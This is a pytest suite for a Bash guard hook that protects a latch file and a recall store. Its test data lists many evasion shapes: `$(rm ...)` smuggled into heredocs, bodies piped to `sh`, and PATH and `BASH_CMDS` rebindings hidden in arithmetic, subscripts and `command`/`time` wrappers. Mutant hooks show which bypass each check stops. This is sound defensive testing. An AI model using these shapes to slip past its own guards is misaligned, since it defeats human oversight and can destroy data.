    """Twin: read an unquoted delimiter as a quoted one and a `$(rm ...)` the
    body runs is left out; keeping the substitutions is what denies it."""
    mutant = _write_mutant(tmp_path, "unquoted_as_quoted", _QUOTED_CHECK, "        if False:\n")
    command = f"cat > {_report(latch_world)} <<EOF\nnote $(rm -f {latch_world.latch.as_posix()})\nEOF"

    _assert_allowed(*_bash(latch_world, command, hook=mutant))
    _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)


_PIPED_CHECK = "        if heredoc.piped:\n            continue\n"
_WRAPPED_CHECK = "        if scan.compound is not None and scan.compound < heredoc.start:\n"
_BEFORE_CHECK = "            if lookup_changed:\n                continue\n"


@pytest.mark.parametrize(
    "name,old,new,shape",
    [
        ("no_piped", _PIPED_CHECK, "", "cat <<'EOF' |\n{change}\nEOF\nsh"),
        ("no_wrapper", _WRAPPED_CHECK, "        if False:\n", "{{\ncat <<'EOF'\n{change}\nEOF\n}} | sh"),
        ("no_before", _BEFORE_CHECK, "", "PATH=/tmp/evil:$PATH\ncat <<'EOF'\n{change}\nEOF"),
    ],
    ids=["pipe-after-the-sink", "wrapper", "lookup-changed-before"],
)
def test_mutant_without_a_narrowed_check_a_shell_runs_the_body(
    latch_world: _StoreWorld, tmp_path: Path, name: str, old: str, new: str, shape: str
) -> None:
    """Twins of the checks that replaced the whole-command pipe and lookup
    fallbacks (issue #176): drop one and a body bash hands to a shell, or to a
    `cat` that PATH points elsewhere, is left out, so the `rm` of the latch in
    it passes. The report with a pipe on a later line passes either way."""
    mutant = _write_mutant(tmp_path, name, old, new)
    command = shape.format(change=f"rm -f {latch_world.latch.as_posix()}")

    _assert_allowed(*_bash(latch_world, command, hook=mutant))
    _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)
    report = f"cat >> {_report(latch_world)} <<'EOF'\n{_REPORT_BODY}EOF\nls | wc -l"
    _assert_allowed(*_bash(latch_world, report, cwd=latch_world.impl, hook=mutant))


# --- Rebinding command lookup without a plain `NAME=` --------------------------
# _command_rebinds reads a command's segment heads split at blanks, so it used
# to miss a rebinding dressed as arithmetic, as a hash-array entry, or as an
# assignment whose value opens a substitution (shlex splits it). Each of these
# changes what a later `uv` or `python` resolves to, so it must refuse the
# recall-script exemption. A read of the latch is refused whatever comes
# before it.

_REBIND_SHAPES = {
    "hash-default": ": ${BASH_CMDS[cat]:=/bin/rm}",
    "hash-default-no-colon": ": ${BASH_CMDS[cat]=/bin/rm}",
    "hash-entry-assign": "BASH_CMDS[cat]=/bin/rm",
    "hash-entry-increment": "[[ 0 -eq BASH_CMDS[cat]++ ]]",
    "hash-entry-preincrement": "[[ 1 -eq ++BASH_CMDS[cat] ]]",
    "hash-entry-compound": "[[ 0 -ne BASH_CMDS[cat]-=-1 ]]",
    "hash-entry-times": "[[ 1 -ne BASH_CMDS[cat]*=1 ]]",
    "hash-entry-in-subscript": "echo ${a[BASH_CMDS[cat]++]}",
    "alias-array": "BASH_ALIASES[x]=y",
    "path-value-substitution": "PATH=$(printf %s /tmp/evil):$PATH",
    "path-value-backtick": "PATH=`printf %s /tmp/evil`:$PATH",
    "test-arithmetic-assignment": "[[ 1 -eq PATH=1 ]]",
    "subscript-assignment": "echo ${a[PATH=1]}",
    "subscript-assignment-bare": "test -v 'a[PATH=1]'",
    "substring-offset-assignment": "s=abc; echo ${s:x=1}",
    # Each `${...}` form that still assigns once a `=` later in it no longer
    # counts: its operator right after the name, through `!` too, and the
    # arithmetic of a substring or a subscript, blanks and nesting included.
    "indirect-default": ": ${!x:=/tmp/evil}",
    "substring-offset": "echo ${PWD:PATH=1}",
    "substring-length-spaced": "echo ${PWD:0:PATH = 1}",
    "substring-after-a-nested-expansion": "echo ${PWD:${#x}:PATH=1}",
    "subscript-spaced": "echo ${a[ PATH = 1 ]}",
    "subscript-of-a-length": "echo ${#a[PATH=1]}",
    "subscript-nested-increment": "echo ${a[b[c]++]}",
    # A subscript where bash evaluates it outside a `${...}`: in a word that
    # assigns to it (blanks split the word for shlex, not for bash), and in a
    # name `-v` reads.
    "assignment-word-spaced-subscript": "a[PATH = 1]=x",
    "assignment-word-subscript-split-by-a-separator": "a[PATH=1 && 1]=x",
    "bracket-test-names-a-subscript": "[ -v 'a[PATH=1]' ]",
    "double-bracket-test-names-a-subscript": "[[ -v a[PATH=1] ]]",
    "number-test-subscript": "[[ 1 -eq a[b[PATH=1]] ]]",
    # The same places, the name spelled in quotes or in pieces, which bash
    # removes before it evaluates the word, and a parameter that carries the
    # name in: the guard reads each word as bash does, its quotes removed.
    "number-test-quoted-name": '[[ "PATH"=1 -eq 1 ]]',
    "number-test-quoted-name-after": '[[ 1 -eq "PATH"=1 ]]',
    "number-test-name-in-pieces": '[[ P"ATH"=1 -eq 1 ]]',
    "number-test-of-a-parameter": "set -- PATH=1; [[ $1 -eq 1 ]]",
    "test-names-a-quoted-subscript": "test -v 'a[\"PATH\"=1]'",
    "bracket-test-names-a-quoted-subscript": "[ -v 'a[\"PATH\"=1]' ]",
    "double-bracket-test-names-a-quoted-subscript": "[[ -v 'a[\"PATH\"=1]' ]]",
    # Any mention of the hash array counts, even a read: a command whose name
    # the text does not spell can write an entry.
    "hash-read-only": "echo ${#BASH_CMDS[@]}",
    "hash-written-by-a-computed-read": "\"$(printf %s r e a d)\" 'BASH_CMDS[cat]' <<< /bin/rm",
    # A rebinding builtin behind `command`, and an assignment behind the `time`
    # keyword, run in this shell as they do at the head.
    "command-export": "command export PATH=/tmp/evil:$PATH",
    "command-option-export": "command -p export PATH=/tmp/evil:$PATH",
    "command-builtin-declare": "command builtin declare -x PATH=/tmp/evil",
    "time-assignment": "time PATH=/tmp/evil:$PATH",
    "time-option-assignment": "time -p PATH=/tmp/evil:$PATH",
    "not-time-assignment": "! time PATH=/tmp/evil:$PATH",
    # A nested subscript, and one with blanks in it, which bash reads as one
    # assignment word and shlex splits.
    "nested-subscript-head": "PATH[a[0]]=/tmp/evil",
    "spaced-subscript-head": "PATH[ 0 ]=/tmp/evil",
}
_REBIND_SHAPE_IDS = tuple(_REBIND_SHAPES)

_REBIND_CONTROLS = {
    # A `==` comparison, a string `[[ = ]]`, a `--long-option`, an `name=value`
    # argument to another command, and a harmless `FOO=$(...)`: none rebinds
    # `cat`, `uv` or `python`, so each keeps the read and the exemption.
    "equality": "[[ 1 == 1 ]]",
    "string-compare": '[[ "$x" = y ]]',
    "long-option": "git log --oneline --format=%H",
    "argument-assignment": "git config user.name=x",
    "harmless-substitution": "msg=$(date +%s)",
    # A `=` later in a `${...}` than its operator is text, and a bracket bash
    # does not evaluate as a subscript is no arithmetic.
    "strip-prefix": "echo ${PWD#*=}",
    "strip-suffix": "echo ${line%=*}",
    "default-holds-equals": "echo ${PATTERN:-a=b}",
    "alternative-holds-equals": "echo ${x:+a=b}",
    "replace-equals": "echo ${x/=/-}",
    "character-class": "grep -c 'a[b=c]' /dev/null",
    "glob-bracket": "ls -d foo[x=y]",
    "invert-with-a-class": "grep -vc 'a[b=c]' /dev/null",
    "number-test": '[[ "$1" == --help || $# -eq 0 ]]',
    # `command -v` and `-V` only look a name up, and a program behind
    # `command` or `time` is no builtin.
    "command-lookup": "command -v uv",
    "command-lookup-of-a-builtin": "command -V export",
    "command-runs-a-program": "command ls /dev/null",
    "timed-program": "time -p ls /dev/null",
}
_REBIND_CONTROL_IDS = tuple(_REBIND_CONTROLS)


@pytest.mark.parametrize("name", _REBIND_SHAPE_IDS)
def test_csr_rebind_shape_before_a_latch_read_denies(latch_world: _StoreWorld, name: str) -> None:
    """A rebinding of `cat` before a read of the latch means the `cat <latch>`
    after it is no longer a read the guard can vouch for, so it is denied."""
    command = f"{_REBIND_SHAPES[name]}; cat {latch_world.latch.as_posix()}"
    _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)


@pytest.mark.parametrize("name", _REBIND_SHAPE_IDS)
def test_csr_rebind_shape_refuses_the_recall_exemption(store_world: _StoreWorld, name: str) -> None:
    """A rebinding of `uv` or `python` anywhere in the command refuses the
    recall-script exemption, so the pinned call that names the store is denied."""
    command = f"{_REBIND_SHAPES[name]}; {_exempt_filter(store_world)}"
    reason = _assert_latch_denied(*_bash(store_world, command), store_world.latch)
    assert "names the recall store" in reason


@pytest.mark.parametrize("name", _REBIND_CONTROL_IDS)
def test_csr_rebind_control_keeps_the_recall_exemption(store_world: _StoreWorld, name: str) -> None:
    """The same controls keep the recall-script exemption."""
    command = f"{_REBIND_CONTROLS[name]}; {_exempt_filter(store_world)}"
    _assert_allowed(*_bash(store_world, command))


def _exemption_twins(tmp_path: Path, edits: list[tuple[str, str]]) -> tuple[Path, Path, Path, Path]:
    """A relocated copy of the hook with `edits` made and one with none, each beside copies of the recall scripts, so
    each exempts its own pinned calls (_write_relocated_guard): the mutant and its scripts folder, then the plain copy
    and its."""
    mutant, mutant_scripts = _write_relocated_guard(tmp_path / "mutant", edits[0])
    source = mutant.read_text(encoding="utf-8")
    for old, new in edits[1:]:
        assert source.count(old) == 1, f"mutation anchor drifted out of the hook: {old!r}"
        source = source.replace(old, new)
    mutant.write_text(source, encoding="utf-8")
    plain, plain_scripts = _write_relocated_guard(tmp_path / "plain", None)
    return mutant, mutant_scripts, plain, plain_scripts


def test_csr_hash_array_mention_is_kept_fail_closed(store_world: _StoreWorld, tmp_path: Path) -> None:
    """Decision: any mention of `BASH_CMDS` or `BASH_ALIASES` keeps counting,
    a read-only one too. A command whose name the text does not spell can
    write an entry (bash runs `read` here, its name taken from `$1`, and maps
    `uv` to `rm`), and the array's name is all the text shows of it. Twin:
    count only the assignment forms, and drop the check on a command name taken
    from an expansion, and that write keeps the recall exemption, while the
    read-only mention the decision costs keeps it too."""
    computed_head = '    return head < len(words) and "$" in written[head]\n'
    mutant, mutant_scripts, plain, plain_scripts = _exemption_twins(
        tmp_path,
        [
            (
                r"(?<![A-Za-z0-9_])BASH_(?:CMDS|ALIASES)(?![A-Za-z0-9_])",
                r"(?<![A-Za-z0-9_])BASH_(?:CMDS|ALIASES)(?:\[[^]]*\])?[+:]?=",
            ),
            (computed_head, "    return False\n"),
        ],
    )
    shapes = ("set -- read; $1 'BASH_CMDS[uv]' <<< /bin/rm; {recall}", "grep -c BASH_CMDS /dev/null; {recall}")
    for shape in shapes:
        command = shape.format(recall=_relocated_control(store_world, plain_scripts))
        _assert_latch_denied(*_bash(store_world, command, hook=plain), store_world.latch)
        _assert_allowed(*_bash(store_world, shape.format(recall=_relocated_control(store_world, mutant_scripts)), hook=mutant))
    assigned = f"BASH_CMDS[uv]=/bin/rm; {_relocated_control(store_world, mutant_scripts)}"
    _assert_latch_denied(*_bash(store_world, assigned, hook=mutant), store_world.latch)


_OPERATOR_CHECK = '        if command.startswith(("=", ":="), after):\n            return True\n'
_SUBSTRING_SPAN = "            spaced.append((after + 1, braces[match.start() + 1]))\n"
_ASSIGNED_SUBSCRIPT = '        if command.startswith(("=", "+="), close + 1):\n'
_NAME_TEST_PIECE = (
    "        if _TEST_COMMAND.search(command, start, end) and _NAME_OPERAND.search(command, start, end):\n"
)
# The lexer's own reading of the same place, which a word in quotes does not escape: a `-v` or `-R` operand that is
# no plain number or name.
_LEXED_NAME_TEST = "        elif word in _NAME_TESTS and index + 1 < len(words):\n"


@pytest.mark.parametrize(
    "name,old,new,shape,lexed",
    [
        ("no_operator", _OPERATOR_CHECK, "", ": ${{!x:=/tmp/evil}}; {recall}", None),
        ("no_substring", _SUBSTRING_SPAN, "            pass\n", "echo ${{PWD:PATH=1}}; {recall}", None),
        ("no_assigned_subscript", _ASSIGNED_SUBSCRIPT, "        if False:\n", "a[PATH=1 && 1]=x; {recall}", None),
        (
            "no_name_test",
            _NAME_TEST_PIECE,
            "        if False:\n",
            "test -v 'a[PATH=1]'; {recall}",
            (_LEXED_NAME_TEST, "        elif False:\n"),
        ),
    ],
    ids=["assigning-operator", "substring", "assignment-word", "minus-v"],
)
def test_mutant_without_an_arithmetic_span_a_rebinding_keeps_the_recall_exemption(
    store_world: _StoreWorld, tmp_path: Path, name: str, old: str, new: str, shape: str, lexed
) -> None:
    """Twins of the spans the narrowed reading still finds: drop one and a
    command that assigns PATH (or, through `${!x:=...}`, whatever `x` names)
    before the pinned recall call keeps the exemption, so the call that names
    the store passes; with it, the call is denied. Where the lexer reads the
    same place too (a `-v` operand), the twin drops that reading as well. Each
    copy of the hook is relocated beside copies of the recall scripts, so it
    exempts its own pinned call."""
    edits = [(old, new)] if lexed is None else [(old, new), lexed]
    mutant, mutant_scripts, plain, plain_scripts = _exemption_twins(tmp_path, edits)

    _assert_allowed(*_bash(store_world, shape.format(recall=_relocated_control(store_world, mutant_scripts)), hook=mutant))
    command = shape.format(recall=_relocated_control(store_world, plain_scripts))
    _assert_latch_denied(*_bash(store_world, command, hook=plain), store_world.latch)


@pytest.mark.parametrize(
    "name,old,new,shape",
    [
        (
            "no_wrapper_peel",
            "        if head not in _CURRENT_SHELL_WRAPPERS:\n",
            "        if True:\n",
            "command export PATH=/tmp/evil:$PATH; {recall}",
        ),
        (
            "no_wrapper_peel_for_time",
            "        if head not in _CURRENT_SHELL_WRAPPERS:\n",
            "        if True:\n",
            "time PATH=/tmp/evil:$PATH; {recall}",
        ),
        (
            "no_joined_subscript",
            "    if _OPEN_SUBSCRIPT_HEAD.match(head) and",
            "    if False and",
            "PATH[ 0 ]=/tmp/evil; {recall}",
        ),
        (
            "flat_subscript",
            r'(?:\[.*\])?\+?=")',
            r'(?:\[[^\]]*\])?\+?=")',
            "PATH[a[0]]=/tmp/evil; {recall}",
        ),
    ],
    ids=["command", "time", "spaced-subscript", "nested-subscript"],
)
def test_mutant_without_the_head_forms_a_rebinding_keeps_the_recall_exemption(
    store_world: _StoreWorld, tmp_path: Path, name: str, old: str, new: str, shape: str
) -> None:
    """Twins of the head forms behind a wrapper or in a subscript bash reads as
    one word: drop one and a command that assigns PATH before the pinned
    recall call keeps the exemption; with it, the call is denied. Each copy of
    the hook is relocated beside copies of the recall scripts."""
    mutant, mutant_scripts, plain, plain_scripts = _exemption_twins(tmp_path, [(old, new)])

    _assert_allowed(*_bash(store_world, shape.format(recall=_relocated_control(store_world, mutant_scripts)), hook=mutant))
    command = shape.format(recall=_relocated_control(store_world, plain_scripts))
    _assert_latch_denied(*_bash(store_world, command, hook=plain), store_world.latch)


def test_mutant_without_the_lookup_case_refuses_command_v(store_world: _StoreWorld, tmp_path: Path) -> None:
    """Twin of `command -v`: read its operand as a head, and a lookup of a
    builtin's name before the pinned recall call refuses the exemption; it
    runs nothing, so the call keeps it."""
    mutant, mutant_scripts, plain, plain_scripts = _exemption_twins(
        tmp_path, [('            if head == "command" and ("v" in option or "V" in option):\n                return False\n', "")]
    )

    command = f"command -V export; {_relocated_control(store_world, mutant_scripts)}"
    _assert_latch_denied(*_bash(store_world, command, hook=mutant), store_world.latch)
    _assert_allowed(*_bash(store_world, f"command -V export; {_relocated_control(store_world, plain_scripts)}", hook=plain))


def test_mutant_every_bracket_a_subscript_refuses_a_character_class(store_world: _StoreWorld, tmp_path: Path) -> None:
    """Twin of the subscript gate: read every `NAME[...]` as a subscript bash
    evaluates, as the reading did before, and `grep 'a[b=c]'` before the
    pinned recall call refuses the exemption; the gate is what keeps it, while
    a real assignment word with a mutating subscript refuses it either way."""
    mutant, mutant_scripts, plain, plain_scripts = _exemption_twins(tmp_path, [(_ASSIGNED_SUBSCRIPT, "        if True:\n")])
    read = "grep -c 'a[b=c]' /dev/null; {recall}"

    command = read.format(recall=_relocated_control(store_world, mutant_scripts))
    _assert_latch_denied(*_bash(store_world, command, hook=mutant), store_world.latch)
    _assert_allowed(*_bash(store_world, read.format(recall=_relocated_control(store_world, plain_scripts)), hook=plain))
    assigned = f"a[PATH=1]=x; {_relocated_control(store_world, plain_scripts)}"
    _assert_latch_denied(*_bash(store_world, assigned, hook=plain), store_world.latch)


@pytest.mark.parametrize(
    "command,expected",
    [
        ("echo ${PWD#*=}\ncat > f <<'EOF'\nrm x\nEOF", "echo ${PWD#*=}\ncat > f <<'EOF'\n"),
        ("echo ${x:-a=b} ${x/=/-}\ncat > f <<'EOF'\nrm x\nEOF", "echo ${x:-a=b} ${x/=/-}\ncat > f <<'EOF'\n"),
        (": ${x:=1}\ncat <<'EOF'\nrm x\nEOF", None),
        (": ${!x=1}\ncat <<'EOF'\nrm x\nEOF", None),
        ("echo ${PWD:PATH=1}\ncat <<'EOF'\nrm x\nEOF", None),
        ("echo ${a[ PATH = 1 ]}\ncat <<'EOF'\nrm x\nEOF", None),
    ],
    ids=[
        "strip-before",
        "default-and-replace-before",
        "default-assigns-before",
        "indirect-assigns-before",
        "substring-assigns-before",
        "subscript-assigns-before",
    ],
)
def test_csr_heredoc_lookup_change_reads_a_parameter_expansion_by_its_operator(
    guard_module, command: str, expected: str | None
) -> None:
    """The heredoc path's `${...}` check is narrowed as the read path's is: a
    `${...}` before a sink keeps its body only when it assigns, by its operator
    or in arithmetic, and a `=` later in one does not. (Any `NAME=` before a
    sink still keeps it there, quotes or not: the heredoc path's own rule.)"""
    assert guard_module._without_heredoc_data(command) == (command if expected is None else expected)


def test_csr_heredoc_report_after_a_strip_expansion_passes(latch_world: _StoreWorld) -> None:
    """End to end on the heredoc path: a report appended from the latch's own
    folder after a `${PWD#*=}` keeps its body data, so its `.**` passes; after
    a `${x:=...}` the body is read, and the `.**` names the latch."""
    report = f"cat >> {_report(latch_world)} <<'EOF'\n{_REPORT_BODY}EOF"
    _assert_allowed(*_bash(latch_world, f"echo ${{PWD#*=}}\n{report}", cwd=latch_world.impl))
    _assert_latch_denied(*_bash(latch_world, f": ${{x:=1}}\n{report}", cwd=latch_world.impl), latch_world.latch)


# Tries a linear-time reading below gets, each timed in this process's CPU seconds, not wall seconds: the suite runs
# under pytest-xdist beside other jobs, and a loaded machine stretches a reading's wall time far more than its CPU
# time. Each reading timed this way is a call into the guard module in this process, which starts no child process,
# so this process's CPU time sees all of it. A try past twice its bound is no slowed linear reading, so it is not
# tried again: a quadratic reading fails after one try, not three.
_LINEAR_TRIES = 3


def _cpu_seconds_per_try(guard_module, read, bound: float) -> list[float]:
    """Time `read()` in this process's CPU seconds, up to `_LINEAR_TRIES`
    times, stopping at the first try under `bound` or over twice it. Every
    cache of the guard module is cleared before each try, so no try measures
    a cache hit left by the one before: `_command_rebinds` and
    `_without_heredoc_data` keep one, and `_without_heredoc_data` calls
    `_command_rebinds`."""
    import time

    spent: list[float] = []
    for _ in range(_LINEAR_TRIES):
        for value in vars(guard_module).values():
            if callable(getattr(value, "cache_clear", None)):
                value.cache_clear()
        started = time.process_time()
        read()
        spent.append(time.process_time() - started)
        if spent[-1] < bound or spent[-1] > 2 * bound:
            break
    return spent


def test_cpu_seconds_per_try_clears_the_caches_before_each_try(guard_module, monkeypatch) -> None:
    """A second try that found the first try's results cached would measure a
    cache hit, and could pass a quadratic reading whose first try landed
    between the bound and twice the bound. A clock that gives every try 1.5
    CPU seconds against a bound of 1 keeps all three tries going."""
    import time

    ticks = iter([0.0, 1.5, 3.0, 4.5, 6.0, 7.5])
    monkeypatch.setattr(time, "process_time", lambda: next(ticks))
    command = "time -p " * 50 + "ls"
    sizes = []

    def read() -> None:
        before = guard_module._command_rebinds.cache_info().currsize
        assert guard_module._command_rebinds(command)
        sizes.append((before, guard_module._command_rebinds.cache_info().currsize))

    assert _cpu_seconds_per_try(guard_module, read, 1.0) == [1.5] * _LINEAR_TRIES
    # Each try starts with an empty cache, and fills it, so the next try's empty start is the clearing's work.
    assert sizes == [(0, 1)] * _LINEAR_TRIES


def test_csr_rebinding_text_is_linear_in_the_command_length(guard_module) -> None:
    """The text scan for rebinding shapes once took time quadratic in the
    command's length: a `[[ ]]` test read lazily to its `]]` from every `[[`,
    a subscript tried from every letter of a long word, and a `${...}` or a
    `PATH[` read to the end from each opener. A hook past its timeout lets
    the call through, so the scan pairs brackets and braces in one pass now.
    The bound is generous: each input took tens of seconds to minutes before.
    It counts CPU seconds, and the best of a few tries counts."""
    inputs = (
        "[[ -eq " * 50000,
        "a" * 200000,
        "${" * 100000,
        " PATH[" * 50000,
        "${a[" * 50000,
        "test -v a[" * 30000,
    )

    def read() -> None:
        for text in inputs:
            guard_module._rebinding_text(text)

    spent = _cpu_seconds_per_try(guard_module, read, 10.0)
    assert min(spent) < 10.0, f"CPU seconds per try: {spent}"


def test_csr_a_run_of_wrappers_is_bounded(guard_module) -> None:
    """Each wrapper ahead of a head makes the scan re-read the rest of its
    segment, so the scan reads at most _MAX_WRAPPERS of them and counts a
    longer run as a rebind: a long run once took time quadratic in its length,
    and a hook past its timeout lets the call through. A short run is read
    through to its head. The long runs are timed in CPU seconds, and the best
    of a few tries counts."""
    limit = guard_module._MAX_WRAPPERS
    assert not guard_module._command_rebinds("time " * limit + "ls")
    assert guard_module._command_rebinds("time " * (limit + 1) + "ls")

    def read() -> None:
        assert guard_module._command_rebinds("time -p " * 50000 + "ls")
        assert guard_module._command_rebinds("command " * 50000 + "ls")

    spent = _cpu_seconds_per_try(guard_module, read, 10.0)
    assert min(spent) < 10.0, f"CPU seconds per try: {spent}"


def test_csr_rebinding_prose_matches_the_reading() -> None:
    """SECURITY.md, the change fragment and the guard's comment say what the
    reading does: a `${...}` counts by its operator, not for any `=` in it; a
    read-only mention of the hash array still counts, by decision; and a
    bracket bash does not evaluate is no subscript."""
    security = (_REPO_ROOT / "SECURITY.md").read_text(encoding="utf-8")
    assert "a `${...}` that holds a `=`" not in security
    assert "a `${...}` that assigns, and any `NAME=` or `NAME[...]=`" in security
    assert "any mention of `BASH_CMDS` or `BASH_ALIASES`, even one that only reads them" in security
    assert "a `${...}` whose operator assigns, a `=` or `:=` right after the name and any subscript" in security
    assert "A `=` later in a `${...}` than its operator (`${PWD#*=}`, `${x:-a=b}`)" in security
    assert "the character class in `grep 'a[b=c]'`" in security
    assert "a rebinding builtin behind `command`, and an assignment behind the `time` keyword" in security
    assert "though `command -v` and `-V` only look a name up" in security
    assert "an assignment word whose subscript nests or holds blanks (`PATH[a[0]]=...`, `PATH[ 0 ]=...`)" in security
    assert "a command name built at run time (`$(echo export) PATH=...`)" in security
    assert "a value that only reaches arithmetic at run time" in security

    fragment = (_REPO_ROOT / "changes" / "guard-rebinds-arithmetic-and-substitution.yaml").read_text(encoding="utf-8")
    assert "a `BASH_CMDS` or `BASH_ALIASES` entry" not in fragment
    assert "(`grep BASH_CMDS <latch>`) is refused too" in fragment
    assert "a bracket that is no subscript (`grep 'a[b=c]' <latch>`) still pass" in fragment
    assert "a rebinding builtin behind `command` and an assignment behind `time`" in fragment
    assert "a command name built at run time, and a value that only reaches arithmetic at run time" in fragment

    source = HOOK.read_text(encoding="utf-8")
    assert "a `${...}` that holds\n#     a `=` assigns" not in source
    assert "it (`${PWD#*=}`, `${line%=*}`, `${x:-a=b}`, `${x/=/-}`) is only text." in source


def test_csr_heredoc_reading_is_linear_in_the_number_of_heredocs(guard_module) -> None:
    """Issue finding on #176's reading: reading the command without its data
    bodies once took time quadratic in the heredoc count, because each sink
    re-scanned the whole growing prefix. It is linear now, so a command with a
    few thousand data heredocs and a trailing `rm <latch>` resolves fast. The
    bound is generous: a regression to the quadratic cost took tens of seconds
    at this size. It counts CPU seconds, and the best of a few tries counts."""
    command = "".join(f"cat >>f{i} <<'EOF'\nrow .**\nEOF\n" for i in range(2000))
    command += "rm -f _bmad-output/implementation-artifacts/.mem-state.json"
    reads = []
    spent = _cpu_seconds_per_try(guard_module, lambda: reads.append(guard_module._without_heredoc_data(command)), 10.0)
    assert min(spent) < 10.0, f"CPU seconds per try: {spent}"
    read = reads[-1]
    # The trailing `rm` is kept (the data bodies are left out), so the command
    # still names the latch and would be denied.
    assert "rm -f _bmad-output/implementation-artifacts/.mem-state.json" in read


def test_csr_process_substitution_inside_a_quoted_body_is_data(latch_world: _StoreWorld) -> None:
    """The section comment says a `<(` or `>(` OUTSIDE the bodies keeps every
    body; one inside a quoted data body does not, since bash runs none of that
    body. The `<(x)` here is data, so the report passes, while the same text
    outside a body keeps the body and is read as commands."""
    latch = latch_world.latch.as_posix()
    inside = f"cat >> {_report(latch_world)} <<'EOF'\n<(x) {latch}\nEOF"
    _assert_allowed(*_bash(latch_world, inside, cwd=latch_world.impl))
    # A `<(` outside the body, even inside single quotes, keeps every body, so
    # the latch named in the kept body is read as a command and denied.
    outside = f"echo '<(x)'\ncat >> {_report(latch_world)} <<'EOF'\n{latch}\nEOF"
    _assert_latch_denied(*_bash(latch_world, outside, cwd=latch_world.impl), latch_world.latch)


def test_csr_a_cat_body_written_to_a_file_another_command_runs_is_a_residual(latch_world: _StoreWorld) -> None:
    """Accepted residual, now disclosed in the fragment: a body `cat` or `tee`
    writes to a file is not read, even when the same command then runs that
    file. A FIFO reader that starts first reads it too, so the comment says
    `another command`, not `a later command`."""
    latch = latch_world.latch.as_posix()
    script = (latch_world.tmp / "s.sh").as_posix()
    written_then_run = f"cat > {script} <<'EOF'\nrm -f {latch}\nEOF\nsh {script}"
    _assert_allowed(*_bash(latch_world, written_then_run, cwd=latch_world.impl))


def test_csr_heredoc_section_comment_and_fragment_match_the_reading() -> None:
    """Findings 4 and 5: the guard's section comment and the change fragment
    describe the reading as the code performs it. A `<(`/`>(` OUTSIDE the
    bodies keeps every body, not a process substitution anywhere; the
    write-then-run residual names `another command`, not only a later one; and
    the fragment discloses the written-file residual and points at SECURITY.md."""
    source = HOOK.read_text(encoding="utf-8")
    assert "A `<(` or `>(` outside the bodies, even inside quotes, keeps every body." in source
    assert "process substitution anywhere keeps every body" not in source
    assert "a body written to a file that another command runs" in source
    assert "a later command runs" not in source

    fragment = (_REPO_ROOT / "changes" / "guard-heredoc-data.yaml").read_text(encoding="utf-8")
    assert "a `<(` or `>(` outside its heredoc bodies" in fragment
    assert "process substitution" not in fragment
    assert "A body that `cat` or `tee` writes to a file is no longer read" in fragment
    assert "the other indirection limits" in fragment


# --- SECURITY.md (CSR-UNIT-042) ------------------------------------------------


def test_csr_security_md_carries_the_left_behind_latch_caveat() -> None:
    """CSR-UNIT-042 (AC-13, AC-33): invariant 6 says a dead run's latch keeps
    denying until the next Stage 1 or its deletion by hand, and that each run
    removes its own with `unlatch`; invariant 7 carries the latch-file
    protection of decision 11, a Bash read included, with no reader list; and
    the count matches the guard's docstring (seven invariants)."""
    text = (_REPO_ROOT / "SECURITY.md").read_text(encoding="utf-8")
    assert "It enforces seven invariants:" in text
    invariants = [line.strip() for line in text.splitlines() if re.match(r"\s+\d\. ", line)]
    assert [line[:2] for line in invariants] == ["1.", "2.", "3.", "4.", "5.", "6.", "7."]
    sixth = invariants[5]
    assert "left behind" in sixth
    assert "Stage 1" in sixth
    assert "delete it by hand" in sixth
    assert "`mem_recall.py unlatch`" in sixth
    assert "not to remove the latch itself" in sixth
    assert "changing the latch file" in invariants[6]
    assert "A Bash segment that names the latch is refused, a read included" in text
    assert not any("- its command is `" in line for line in text.splitlines())
    module = _load_guard_module()
    assert not hasattr(module, "_LATCH_READERS")
    doc = module.__doc__
    assert "  7. Cross-Session Recall, local run store" in doc
    assert "latch file" in doc


# --- #179: long runs of one shell word ----------------------------------------
# The leading-noise strip dropped one word per pass and copied the rest each
# time, so a long run of `!` cost time quadratic in its length; and each exec
# wrapper ahead of a head was read by a recursive call, so a long run of them
# overflowed Python's recursion limit. A hook past its timeout, and a hook that
# exits on an exception, both make no decision, and the command goes through.


def _quadratic_strip(guard, tokens: list[str]) -> list[str]:
    """The leading-noise strip as 3.2.0 shipped it, one word per pass with a
    copy each time: the reference the linear strip must match word for word."""
    while True:
        index = 0
        while index < len(tokens) and guard._ASSIGNMENT.match(tokens[index]):
            index += 1
        stripped = tokens[index:]
        if stripped:
            head = stripped[0]
            bare = head.lstrip(guard._GROUP_OPENERS)
            redirect = guard._REDIRECTION.match(head)
            if bare != head:
                stripped = ([bare] + stripped[1:]) if bare else stripped[1:]
            elif head == "function" and len(stripped) > 1:
                stripped = stripped[2:]
            elif head == "coproc" and len(stripped) > 2 and stripped[2] in ("{", "("):
                stripped = stripped[2:]
            elif head.lower() in guard._SHELL_KEYWORDS:
                stripped = stripped[1:]
            elif redirect:
                alone = redirect.end() == len(head)
                target_is_git = alone and len(stripped) > 1 and os.path.basename(stripped[1]).lower() == "git"
                stripped = stripped[2:] if alone and not target_is_git else stripped[1:]
            elif head.isdigit() and len(stripped) > 1 and guard._REDIRECTION.match(stripped[1]):
                stripped = stripped[1:]
        if stripped == tokens:
            return stripped
        tokens = stripped


# One word of each kind the strip reads, in the spellings that change its
# path: keywords in either case, openers alone, glued and nested, assignments,
# `function` and `coproc` with what follows them, redirections alone and
# glued, descriptors, and the heads it must stop at.
_STRIP_VOCABULARY = (
    "", "!", "if", "IF", "then", "fi", "do", "done", "{", "}", "(", ")", "((", "({", "(git", "({git",
    "{(", "FOO=1", "(FOO=1", "{FOO=", "a=b", "=x", "function", "Function", "f", "coproc", "Coproc",
    ">", ">>", "2>&1", ">out", "2", "12", ">&", "2>&", "<<", "<<<", "<", "&>", ">|", "<>", "<&",
    "git", "/usr/bin/git", "GIT", "commit", "ls", "time", "env", "-p", "--",
)


def test_the_linear_strip_reads_every_word_list_as_the_quadratic_one_did(guard_module) -> None:
    """Issue #179: the strip moves an index now, and returns exactly what the
    3.2.0 strip returned: every list of up to three words over the vocabulary,
    and seeded random lists of four to twelve, without changing its input."""
    import itertools
    import random

    lists: list[list[str]] = [
        list(words) for size in range(4) for words in itertools.product(_STRIP_VOCABULARY, repeat=size)
    ]
    rng = random.Random(179)
    lists += [[rng.choice(_STRIP_VOCABULARY) for _ in range(rng.randint(4, 12))] for _ in range(20_000)]
    for words in lists:
        before = list(words)
        assert guard_module._strip_leading_noise(words) == _quadratic_strip(guard_module, list(words)), words
